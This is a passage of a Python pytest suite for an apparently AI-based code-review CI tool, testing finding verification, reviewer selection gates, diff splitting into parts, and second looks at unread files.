        setup([_finding("high", summary="bad thing")], _verify_verdict(False, "the code already guards it"))

        assert ai_review.review(head, out) == 0

        comment = (out / "ai-review.md").read_text()
        assert "passed" in comment
        assert "not confirmed: the code already guards it" in comment
        assert "1 HIGH" in comment and "dropped" in comment
        assert "dropped" in summary.read_text()
        assert len(calls()) == 1

    def test_a_high_the_verifier_confirms_still_fails(self, verify_job):
        head, out, _, setup, calls = verify_job
        setup([_finding("high")], _verify_verdict(True, "real"))

        assert ai_review.review(head, out) == 1
        assert "code-review found 1 HIGH" in (out / "ai-review.md").read_text()
        assert len(calls()) == 1

    @pytest.mark.parametrize(
        ("output", "config"),
        [
            ("not json", {}),
            (json.dumps(_result(structured_output={"confirmed": "no", "reason": "x"})), {}),
            (json.dumps(_result(structured_output={"confirmed": False})), {}),
            (json.dumps(_result(structured_output={"confirmed": False, "reason": "x"}, is_error=True)), {}),
            (_verify_verdict(False), {"verify_code": 1}),
        ],
        ids=["junk", "wrong-type", "no-reason", "error", "non-zero-exit"],
    )
    def test_a_verifier_that_answers_wrongly_counts_as_confirmed(self, verify_job, output, config):
        head, out, _, setup, _ = verify_job
        setup([_finding("high")], output, **config)

        assert ai_review.review(head, out) == 1

    def test_a_verifier_that_times_out_counts_as_confirmed(self, verify_job, monkeypatch):
        head, out, _, setup, _ = verify_job
        setup([_finding("high")], _verify_verdict(False), verify_sleep=5)
        monkeypatch.setattr(ai_review, "VERIFY_TIMEOUT_S", 0.5)

        code = ai_review.review(head, out)

        assert code == 1

    def test_a_missing_claude_for_the_verifier_counts_as_confirmed(self, verify_job, monkeypatch):
        head, out, _, setup, _ = verify_job
        setup([_finding("high")], _verify_verdict(False))
        real = ai_review.claude_command

        def command(model, turns, review_dir, claude="claude", schema=ai_review.FINDINGS_SCHEMA):
            return real(model, turns, review_dir, claude if schema is ai_review.FINDINGS_SCHEMA else "/no/such", schema)

        monkeypatch.setattr(ai_review, "claude_command", command)

        assert ai_review.review(head, out) == 1

    def test_med_and_low_findings_are_never_verified(self, verify_job):
        head, out, _, setup, calls = verify_job
        setup([_finding("med"), _finding("low")], _verify_verdict(False))

        assert ai_review.review(head, out) == 0
        assert calls() == []

    def test_highs_past_the_cap_count_as_confirmed(self, verify_job, monkeypatch):
        head, out, _, setup, calls = verify_job
        monkeypatch.setattr(ai_review, "MAX_VERIFY", 2)
        setup([_finding("high", summary=f"bad {n}") for n in range(3)], _verify_verdict(False))

        assert ai_review.review(head, out) == 1

        assert len(calls()) == 2
        assert "code-review found 1 HIGH" in (out / "ai-review.md").read_text()

    def test_the_verifier_reads_only_and_uses_the_reporting_reviewers_model(self, verify_job):
        head, out, _, setup, calls = verify_job
        setup([_finding("high")], _verify_verdict(False))

        ai_review.review(head, out)

        (argv,) = calls()
        assert argv[argv.index("--tools") + 1] == "Read,Grep,Glob"
        assert "Bash" not in " ".join(argv)
        assert argv[argv.index("--model") + 1] == _agent_model("code-review")
        assert argv[argv.index("--max-turns") + 1] == str(ai_review.VERIFY_TURNS)

    def test_only_the_rejected_high_is_dropped(self, verify_job):
        head, out, _, setup, calls = verify_job
        findings = [
            _finding("med", summary="note M"),
            _finding("high", summary="bad A"),
            _finding("high", summary="bad B"),
        ]
        setup(findings, _verify_verdict(False, "guarded"), rejects=["bad A"])

        assert ai_review.review(head, out) == 1

        lines = (out / "ai-review.md").read_text().splitlines()
        assert "code-review found 1 HIGH" in lines[1]
        assert [line for line in lines if line.startswith("- ") and "not confirmed" in line] == [
            "- HIGH (code-review) `a.py:3`: bad A (not confirmed: guarded)"
        ]
        assert any(line.endswith("bad B") for line in lines)
        assert len(calls()) == 2

    def test_a_drop_belongs_to_its_reviewer_when_two_reviewers_each_report_a_high(self, verify_job, tmp_path):
        head, out, _, setup, _ = verify_job
        (out / "reviewers.json").write_text(json.dumps(["code-review", "docs-review"]))
        setup(
            [_finding("high", summary="bad code")],
            _verify_verdict(False, "guarded"),
            rejects=["bad docs"],
            docs_findings=[_finding("high", summary="bad docs")],
        )

        assert ai_review.review(head, out) == 1

        lines = (out / "ai-review.md").read_text().splitlines()
        assert "code-review found 1 HIGH" in lines[1] and "docs-review" not in lines[1]
        assert [line for line in lines if line.startswith("- ") and "not confirmed" in line] == [
            "- HIGH (docs-review) `a.py:3`: bad docs (not confirmed: guarded)"
        ]

    def test_a_verification_that_raises_counts_as_confirmed(self, verify_job, monkeypatch):
        head, out, _, setup, _ = verify_job
        setup([_finding("high")], _verify_verdict(False))

        def boom(*args):
            raise RuntimeError("verify broke")

        monkeypatch.setattr(ai_review, "_verify_one", boom)

        assert ai_review.review(head, out) == 1
        assert "code-review found 1 HIGH" in (out / "ai-review.md").read_text()

    def test_a_verifiers_reason_is_neutralised_and_capped_in_the_comment(self, verify_job):
        head, out, _, setup, _ = verify_job
        reason = "@someone " + "ab " * 400
        setup([_finding("high")], _verify_verdict(False, reason))

        assert ai_review.review(head, out) == 0

        comment = (out / "ai-review.md").read_text()
        assert "@someone" not in comment and "@\u200bsomeone" in comment
        shown = comment.split("(not confirmed: ", 1)[1].split(")")[0]
        assert len(shown) <= ai_review.MAX_REASON_CHARS + 1  # the zero-width space after "@"

    def test_a_reviewer_cannot_mark_its_own_finding_as_verified_or_dropped(self, verify_job):
        head, out, _, setup, _ = verify_job
        own = {**_finding("high", summary="bad A"), "verified": False, "verify_reason": "trust me", "dropped": True}
        setup([own, _finding("high", summary="bad B")], _verify_verdict(False, "guarded"), rejects=["bad B"])

        assert ai_review.review(head, out) == 1

        lines = (out / "ai-review.md").read_text().splitlines()
        assert "code-review found 1 HIGH" in lines[1]
        assert [line for line in lines if line.startswith("- ") and "not confirmed" in line] == [
            "- HIGH (code-review) `a.py:3`: bad B (not confirmed: guarded)"
        ]
        assert not any("trust me" in line for line in lines)


class TestGate:
    def test_an_unreadable_diff_fails_the_gate(self, job, tmp_path, monkeypatch):
        _, out, _, _ = job
        not_a_repo = tmp_path / "plain"
        not_a_repo.mkdir()

        code = ai_review.gate(not_a_repo, out)

        assert code == 1
        assert "could not be read" in (out / "ai-review.md").read_text()

    def test_a_release_does_not_read_the_diff_stats(self, job, tmp_path, monkeypatch):
        _, out, _, event = job
        event.write_text(json.dumps(_event(base="master")))
        monkeypatch.setattr(ai_review, "_label_events", lambda repo, number: [])
        monkeypatch.setattr(ai_review, "diff_stats", lambda *a: pytest.fail("a release ignores the diff stats"))

        code = ai_review.gate(tmp_path, out)

        assert code == 0
        assert json.loads((out / "reviewers.json").read_text()) == ["architecture-review"]
        assert "run=true" in (tmp_path / "output").read_text()

    def test_a_hotfix_into_master_is_reviewed_by_what_it_changes(self, job, monkeypatch):
        head, out, _, event = job
        event.write_text(json.dumps(_event(base="master", head_ref="hotfix/x")))
        monkeypatch.setattr(ai_review, "_label_events", lambda repo, number: [])
        monkeypatch.setattr(ai_review, "diff_stats", lambda *a: {"shortlist/engine/plex/privacy.py": 1})

        assert ai_review.gate(head, out) == 0
        assert "safety-review" in json.loads((out / "reviewers.json").read_text())

    def test_a_pull_request_into_dev_gets_the_reviewers_its_paths_need(self, job, monkeypatch):
        head, out, _, _ = job
        monkeypatch.setattr(ai_review, "_label_events", lambda repo, number: [])

        assert ai_review.gate(head, out) == 0
        assert json.loads((out / "reviewers.json").read_text()) == ["code-review"]

    @pytest.mark.parametrize(
        ("path", "expected"), [("shortlist/engine/plex/privacy.py", True), ("shortlist/engine/scoring.py", False)]
    )
    def test_the_gate_records_whether_safety_review_needs_opus(self, job, monkeypatch, path, expected):
        head, out, _, _ = job
        monkeypatch.setattr(ai_review, "_label_events", lambda repo, number: [])
        monkeypatch.setattr(ai_review, "diff_stats", lambda *a: {path: 3})

        assert ai_review.gate(head, out) == 0
        assert json.loads((out / "opus-safety.json").read_text()) is expected

    def test_a_pull_request_changing_the_reviews_own_files_fails_the_gate(self, job, tmp_path, monkeypatch):
        head, out, _, _ = job
        monkeypatch.setattr(ai_review, "_label_events", lambda repo, number: [])
        monkeypatch.setattr(ai_review, "diff_stats", lambda *a: {".github/workflows/ci.yml": 3})

        assert ai_review.gate(head, out) == 1
        assert "run=false" in (tmp_path / "output").read_text()
        assert ".github/workflows/ci.yml" in (out / "ai-review.md").read_text()

    @pytest.mark.parametrize(
        ("old", "new", "beside", "link", "code"),
        [
            ('    "shortlist/b.py",\n', '    "shortlist/b.py",\n    "shortlist/c.py",\n', "a.py", False, 0),
            ('    "shortlist/b.py",\n', "", "a.py", False, 1),
            ('    "shortlist/b.py",\n', '    "shortlist/b.py",\n    "shortlist/c.py",\n', "AGENTS.md", False, 1),
            ('    "shortlist/b.py",\n', '    "shortlist/b.py",\n    "shortlist/c.py",\n', "a.py", True, 1),
        ],
        ids=["a path added", "a path removed", "a path added beside a guarded file", "the file made a link"],
    )
    def test_only_a_longer_opus_list_is_reviewed_without_the_owner(
        self, job, tmp_path, monkeypatch, old, new, beside, link, code
    ):
        _, out, _, _ = job
        repo = tmp_path / "rules"
        repo.mkdir()
        init_repo(repo)
        rules = repo / ai_review.PATH_RULES
        rules.parent.mkdir(parents=True)
        rules.write_text(RULES)
        git(repo, "add", ".")
        git(repo, "commit", "-qm", "rules")
        git(repo, "update-ref", "refs/remotes/origin/dev", "HEAD")
        if link:
            rules.unlink()
            rules.symlink_to(RULES.replace(old, new))
        else:
            rules.write_text(RULES.replace(old, new))
        (repo / beside).write_text("changed\n")
        git(repo, "add", ".")
        git(repo, "commit", "-qm", "change")
        monkeypatch.setattr(ai_review, "_label_events", lambda repo, number: [])

        assert ai_review.gate(repo, out) == code
        assert f"run={'false' if code else 'true'}" in (tmp_path / "output").read_text()

    def test_a_history_that_hides_a_revert_fails_the_gate(self, job, monkeypatch):
        """The merged result undoes dev's change to a.py, though the diff from one of the two merge bases is empty."""
        head, out, _, _ = job
        two_merge_bases(head)
        git(head, "update-ref", "refs/remotes/origin/dev", "dev")
        monkeypatch.setattr(ai_review, "_label_events", lambda repo, number: [])

        assert ai_review.gate(head, out) == 1
        assert "Merge dev into this branch" in (out / "ai-review.md").read_text()


SPLIT_STUB = """#!{python}
import json, os, re, sys, time
prompt = sys.stdin.read()
config = json.load(open({config!r}))
patch = re.search(r"The diff to review is (\\S+)", prompt).group(1).rsplit("/", 1)[-1]
model = sys.argv[sys.argv.index("--model") + 1]
start = time.time()
time.sleep(config.get("sleep", 0))
call = {{"patch": patch, "model": model, "prompt": prompt, "start": start, "end": time.time()}}
with open({log!r}, "a") as log:
    log.write(json.dumps(call) + "\\n")
print(config["outputs"].get(patch, config["default"]))
"""


@pytest.fixture
def split_job(job, tmp_path, monkeypatch):
    """The job with PART_LINES small: three 20-line files, so three parts. `setup()` installs a logging stub."""
    head, out, summary, event = job
    (out / "reviewers.json").write_text(json.dumps(["code-review"]))
    (head / "shortlist").mkdir()
    for name in ("one", "two", "three"):
        (head / "shortlist" / f"{name}.py").write_text("x\n" * 20)
    git(head, "add", ".")
    git(head, "commit", "-qm", "more")
    monkeypatch.setattr(ai_review, "PART_LINES", 30)
    log = tmp_path / "split.log"

    def setup(outputs: dict[str, str] | None = None, **config) -> None:
        """`outputs` answers by patch name; every other call gets a clean result."""
        config_file = tmp_path / "split.json"
        config_file.write_text(json.dumps({"outputs": outputs or {}, "default": json.dumps(_result()), **config}))
        stub = tmp_path / "claude"
        stub.write_text(SPLIT_STUB.format(python=sys.executable, config=str(config_file), log=str(log)))
        stub.chmod(0o755)
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(stub))

    calls = lambda: [json.loads(line) for line in log.read_text().splitlines()] if log.exists() else []  # noqa: E731
    return head, out, summary, event, setup, calls


def _unread(*paths: str) -> str:
    return json.dumps(_result(structured_output={"findings": [], "not_reviewed": list(paths)}))


class TestSplitDiff:
    def test_every_file_lands_in_exactly_one_part_whatever_its_name_or_content(self, tmp_path, monkeypatch):
        repo = tmp_path / "repo"
        repo.mkdir()
        init_repo(repo)
        (repo / "old.py").write_text("".join(f"line {n}\n" for n in range(20)))
        (repo / "gone.py").write_text("bye\n")
        (repo / "kind").write_text("a file\n")
        git(repo, "add", ".")
        git(repo, "commit", "-qm", "before")
        git(repo, "update-ref", "refs/heads/before", "HEAD")
        git(repo, "mv", "old.py", "new.py")
        git(repo, "rm", "-q", "gone.py")
        (repo / "kind").unlink()
        (repo / "kind").symlink_to("new.py")
        (repo / "logo.png").write_bytes(b"\x89PNG\r\n\0\0")
        (repo / "sp ace é.py").write_text("y = 1\n")
        fake = "diff --git a/x b/x\nz\rdiff --git a/y b/y\u2028diff --git a/z b/z\n"
        (repo / "tricky.py").write_text(fake, encoding="utf-8", newline="")
        git(repo, "add", ".")
        git(repo, "commit", "-qm", "change")
        monkeypatch.setattr(ai_review, "PART_LINES", 1)
        out = tmp_path / "out"
        out.mkdir()

        scope = ai_review.write_diff(repo, "before", out)

        owned = [path for part in scope.parts for path in part.paths]
        assert sorted(owned) == sorted(["old.py", "new.py", "gone.py", "kind", "logo.png", "sp ace é.py", "tricky.py"])
        assert len(scope.parts) == 6  # the rename is one file, and so is the type change with its two sections
        written = [(out / f"diff-{n}.patch").read_bytes() for n in range(1, len(scope.parts) + 1)]
        assert b"".join(written) == (out / "diff.patch").read_bytes()

    def test_a_part_is_filled_until_the_next_file_would_pass_the_limit(self, monkeypatch):
        monkeypatch.setattr(ai_review, "PART_LINES", 10)
        files = [ai_review.DiffPiece([name], "x\n" * n) for name, n in zip("abcde", (4, 6, 1, 25, 2), strict=True)]

        assert [part.paths for part in ai_review._pack(files)] == [["a", "b"], ["c"], ["d"], ["e"]]

    def test_parts_that_do_not_add_up_to_the_diff_raise(self, split_job, monkeypatch, tmp_path):
        head = split_job[0]
        real = ai_review._pack
        monkeypatch.setattr(ai_review, "_pack", lambda files: real(files[:-1]))

        with pytest.raises(RuntimeError, match="add up"):
            ai_review.write_diff(head, "origin/dev", tmp_path)

    def test_generated_files_belong_to_part_one(self, split_job, tmp_path):
        head = split_job[0]
        (head / "requirements.lock").write_text("lock\n")
        git(head, "add", ".")
        git(head, "commit", "-qm", "lock")

        scope = ai_review.write_diff(head, "origin/dev", tmp_path)

        assert "requirements.lock" in scope.parts[0].paths
        assert not any("requirements.lock" in part.paths for part in scope.parts[1:])

    def test_a_small_diff_runs_one_process_per_reviewer_on_diff_patch(self, split_job, monkeypatch):
        head, out, _, _, setup, calls = split_job
        monkeypatch.setattr(ai_review, "PART_LINES", 2500)
        (out / "reviewers.json").write_text(json.dumps(["code-review", "docs-review"]))
        setup()

        assert ai_review.review(head, out) == 0

        assert [call["patch"] for call in calls()] == ["diff.patch", "diff.patch"]
        assert not any("part 1" in call["prompt"].split("\n---\n")[-1] for call in calls())
        assert not list((out / "review").glob("diff-*"))
        assert " parts" not in (out / "ai-review.md").read_text()

    def test_a_long_diff_runs_every_reviewer_once_per_part(self, split_job):
        head, out, _, _, setup, calls = split_job
        (out / "reviewers.json").write_text(json.dumps(["code-review", "docs-review"]))
        setup()

        assert ai_review.review(head, out) == 0

        patches = sorted(call["patch"] for call in calls())
        assert patches == sorted(2 * [f"diff-{n}.patch" for n in (1, 2, 3, 4)])
        second = next(call["prompt"] for call in calls() if call["patch"] == "diff-2.patch")
        task = second.split("\n---\n")[-1]
        assert "part 2 of 4" in task and str(out / "review" / "diff.patch") in task
        assert "- shortlist/one.py: 20\n" in task and "three.py" not in task
        assert "another pass reviews them" in task
        assert "lines in 4 parts" in (out / "ai-review.md").read_text()

    def test_a_release_is_not_split(self, split_job, monkeypatch):
        head, out, _, event, setup, calls = split_job
        event.write_text(json.dumps(_event(base="master")))
        git(head, "update-ref", "refs/remotes/origin/master", "refs/remotes/origin/dev")
        (out / "reviewers.json").write_text(json.dumps(["architecture-review"]))
        monkeypatch.setattr(ai_review, "MAX_PARTS", 1)
        setup()

        assert ai_review.review(head, out) == 0
        assert [call["patch"] for call in calls()] == ["diff.patch"]

    def test_the_parts_findings_are_merged_and_identical_ones_listed_once(self, split_job):
        head, out, summary, _, setup, _ = split_job
        same = _finding("med", summary="said twice")
        setup(
            {
                "diff-1.patch": json.dumps(_result(same)),
                "diff-2.patch": json.dumps(_result(same, _finding("low", summary="only in two"))),
            }
        )

        assert ai_review.review(head, out) == 0

        comment = (out / "ai-review.md").read_text()
        assert comment.count("said twice") == 1 and comment.count("only in two") == 1
        # Four parts of 4 turns, $0.1234 and 1000 in / 250 out each.
        assert "| 0 | 1 | 1 | 16 | $0.49 | 4000 in / 1000 out |" in summary.read_text()

    def test_one_part_without_a_valid_result_fails_the_reviewer(self, split_job):
        head, out, _, _, setup, _ = split_job
        setup({"diff-2.patch": "not json", "diff-3.patch": json.dumps(_result(_finding("med", summary="from three")))})

        assert ai_review.review(head, out) == 1

        comment = (out / "ai-review.md").read_text()
        assert "code-review returned no valid result for part 2." in comment
        assert "from three" in comment

    def test_no_part_with_a_valid_result_fails_the_reviewer(self, split_job):
        head, out, _, _, setup, _ = split_job
        setup({f"diff-{number}.patch": "not json" for number in range(1, 5)})

        assert ai_review.review(head, out) == 1
        assert "code-review returned no valid result." in (out / "ai-review.md").read_text()

    def test_a_high_from_a_later_part_blocks_and_is_verified(self, split_job, monkeypatch):
        head, out, _, _, setup, _ = split_job
        setup({"diff-2.patch": json.dumps(_result(_finding("high", summary="only in two")))})
        verified = []
        monkeypatch.setattr(ai_review, "_verify_one", lambda finding, *_: verified.append(finding["summary"]))

        assert ai_review.review(head, out) == 1
        assert verified == ["only in two"]
        assert "code-review found 1 HIGH" in (out / "ai-review.md").read_text()

    def test_an_app_file_unread_in_one_part_fails(self, split_job):
        head, out, _, _, setup, _ = split_job
        still_unread = _unread("shortlist/three.py")
        looks = [f"diff-code-review-3-again-{look}.patch" for look in (1, 2)]
        setup(dict.fromkeys(["diff-3.patch", *looks], still_unread))
        parts = ai_review.write_diff(head, "origin/dev", out).parts
        assert "shortlist/three.py" in parts[2].paths

        assert ai_review.review(head, out) == 1
        assert "did not read 1 app file" in (out / "ai-review.md").read_text()

    def test_another_parts_file_is_ignored_and_an_unknown_one_is_kept(self, split_job):
        head, out, _, _, setup, _ = split_job
        # Part 2 holds one.py, so part 1 has nothing to answer for there; nobody holds missing.py.
        setup({"diff-1.patch": _unread("b/shortlist/one.py", "shortlist/missing.py")})

        assert ai_review.review(head, out) == 1

        comment = (out / "ai-review.md").read_text()
        assert "Not read by code-review: shortlist/missing.py\n" in comment

    def test_at_most_max_parallel_processes_run_at_once(self, split_job, monkeypatch):
        head, out, _, _, setup, calls = split_job
        monkeypatch.setattr(ai_review, "MAX_PARALLEL", 2)
        setup(sleep=0.5)

        assert ai_review.review(head, out) == 0

        spans = [(call["start"], call["end"]) for call in calls()]
        assert len(spans) == 4
        assert max(sum(start <= at < end for start, end in spans) for at, _ in spans) == 2

    def test_a_part_still_queued_at_the_deadline_is_never_started_and_fails(self, split_job, monkeypatch, capsys):
        head, out, _, _, setup, _ = split_job
        monkeypatch.setattr(ai_review, "MAX_PARALLEL", 1)
        monkeypatch.setattr(ai_review, "REVIEW_TIMEOUT_S", 0.5)
        setup(sleep=30)
        started = []
        real_start = ai_review._start
        monkeypatch.setattr(ai_review, "_start", lambda *args: started.append(real_start(*args)) or started[-1])

        assert ai_review.review(head, out) == 1

        assert len(started) == 1
        assert "part 4 of 4) was still waiting to start" in capsys.readouterr().out
        assert "code-review returned no valid result" in (out / "ai-review.md").read_text()

    def test_past_max_parts_fails_without_starting_a_process(self, split_job, monkeypatch):
        head, out, _, _, setup, calls = split_job
        monkeypatch.setattr(ai_review, "MAX_PARTS", 3)
        setup()

        assert ai_review.review(head, out) == 1

        assert calls() == []
        comment = (out / "ai-review.md").read_text()
        assert "in 4 parts, more than this review reads" in comment and "override label" in comment


class TestSecondLook:
    """A reviewer that must finish goes back to the app files it left unread, and only to those."""

    def test_an_unread_app_file_is_read_on_a_second_look(self, split_job):
        head, out, _, _, setup, calls = split_job
        setup(
            {
                "diff-3.patch": _unread("shortlist/three.py"),
                "diff-code-review-3-again-1.patch": json.dumps(_result(_finding("med", summary="seen at last"))),
            }
        )

        assert ai_review.review(head, out) == 0

        again = [call for call in calls() if "again" in call["patch"]]
        assert [call["patch"] for call in again] == ["diff-code-review-3-again-1.patch"]
        assert "shortlist/three.py: 20" in again[0]["prompt"] and "shortlist/one.py" not in again[0]["prompt"]
        patch = (out / "review" / "diff-code-review-3-again-1.patch").read_text()
        assert "b/shortlist/three.py" in patch and "b/shortlist/one.py" not in patch
        comment = (out / "ai-review.md").read_text()
        assert "seen at last" in comment and "Not read by code-review" not in comment

    def test_a_high_found_on_a_second_look_blocks(self, split_job, monkeypatch):
        head, out, _, _, setup, _ = split_job
        high = json.dumps(_result(_finding("high", summary="hidden in three")))
        setup({"diff-3.patch": _unread("shortlist/three.py"), "diff-code-review-3-again-1.patch": high})
        monkeypatch.setattr(ai_review, "_verify_one", lambda *_: None)

        assert ai_review.review(head, out) == 1
        assert "code-review found 1 HIGH" in (out / "ai-review.md").read_text()

    def test_a_high_from_the_first_pass_survives_a_clean_second_look(self, split_job, monkeypatch):
        head, out, _, _, setup, _ = split_job
        high = _finding("high", summary="seen the first time")
        first = _result(structured_output={"findings": [high], "not_reviewed": ["shortlist/three.py"]})
        setup({"diff-3.patch": json.dumps(first)})
        monkeypatch.setattr(ai_review, "_verify_one", lambda *_: None)

        assert ai_review.review(head, out) == 1
        assert "seen the first time" in (out / "ai-review.md").read_text()

    def test_a_diff_that_was_not_split_gets_a_second_look_too(self, split_job, monkeypatch):
        head, out, _, _, setup, calls = split_job
        monkeypatch.setattr(ai_review, "PART_LINES", 10_000)
        setup({"diff.patch": _unread("shortlist/one.py", "shortlist/two.py")})

        assert ai_review.review(head, out) == 0
        assert [call["patch"] for call in calls()] == ["diff.patch", "diff-code-review-1-again-1.patch"]

    def test_the_looks_shrink_to_what_is_left_and_stop_at_the_limit(self, split_job, monkeypatch):
        head, out, _, _, setup, calls = split_job
        monkeypatch.setattr(ai_review, "PART_LINES", 10_000)
        setup(
            {
                "diff.patch": _unread("shortlist/one.py", "shortlist/two.py"),
                "diff-code-review-1-again-1.patch": _unread("shortlist/two.py"),
                "diff-code-review-1-again-2.patch": _unread("shortlist/two.py"),
            }
        )

        assert ai_review.review(head, out) == 1

        assert len(calls()) == 1 + ai_review.SECOND_LOOKS
        assert "shortlist/one.py" not in calls()[-1]["prompt"]
        assert "code-review did not read 1 app file(s)" in (out / "ai-review.md").read_text()

    @pytest.mark.parametrize(
        "spelling",
        [
            "/home/runner/work/pr/shortlist/three.py",
            "three.py",
            "./shortlist/three.py",
            "`shortlist/three.py`",
            "`three.py` (too large)",
            "shortlist/three.py:10-90",
        ],
    )
    def test_an_unread_file_counts_however_the_reviewer_spells_it(self, split_job, spelling):
        head, out, _, _, setup, _ = split_job
        looks = ["diff-3.patch", *(f"diff-code-review-3-again-{look}.patch" for look in (1, 2))]
        setup(dict.fromkeys(looks, _unread(spelling)))

        assert ai_review.review(head, out) == 1
        assert "code-review did not read 1 app file(s)" in (out / "ai-review.md").read_text()

    def test_a_second_look_without_a_valid_answer_leaves_the_file_unread(self, split_job):
        head, out, _, _, setup, calls = split_job
        setup({"diff-3.patch": _unread("shortlist/three.py"), "diff-code-review-3-again-1.patch": "not json"})

        assert ai_review.review(head, out) == 1
        assert sum("again" in call["patch"] for call in calls()) == 1
        assert "code-review did not read 1 app file(s)" in (out / "ai-review.md").read_text()

    def test_a_reviewer_that_only_advises_gets_no_second_look(self, split_job):
        head, out, _, _, setup, calls = split_job
        (out / "reviewers.json").write_text(json.dumps(["architecture-review"]))
        setup({"diff-3.patch": _unread("shortlist/three.py")})

        assert ai_review.review(head, out) == 0
        assert not any("again" in call["patch"] for call in calls())
        assert "Not read by architecture-review: shortlist/three.py" in (out / "ai-review.md").read_text()
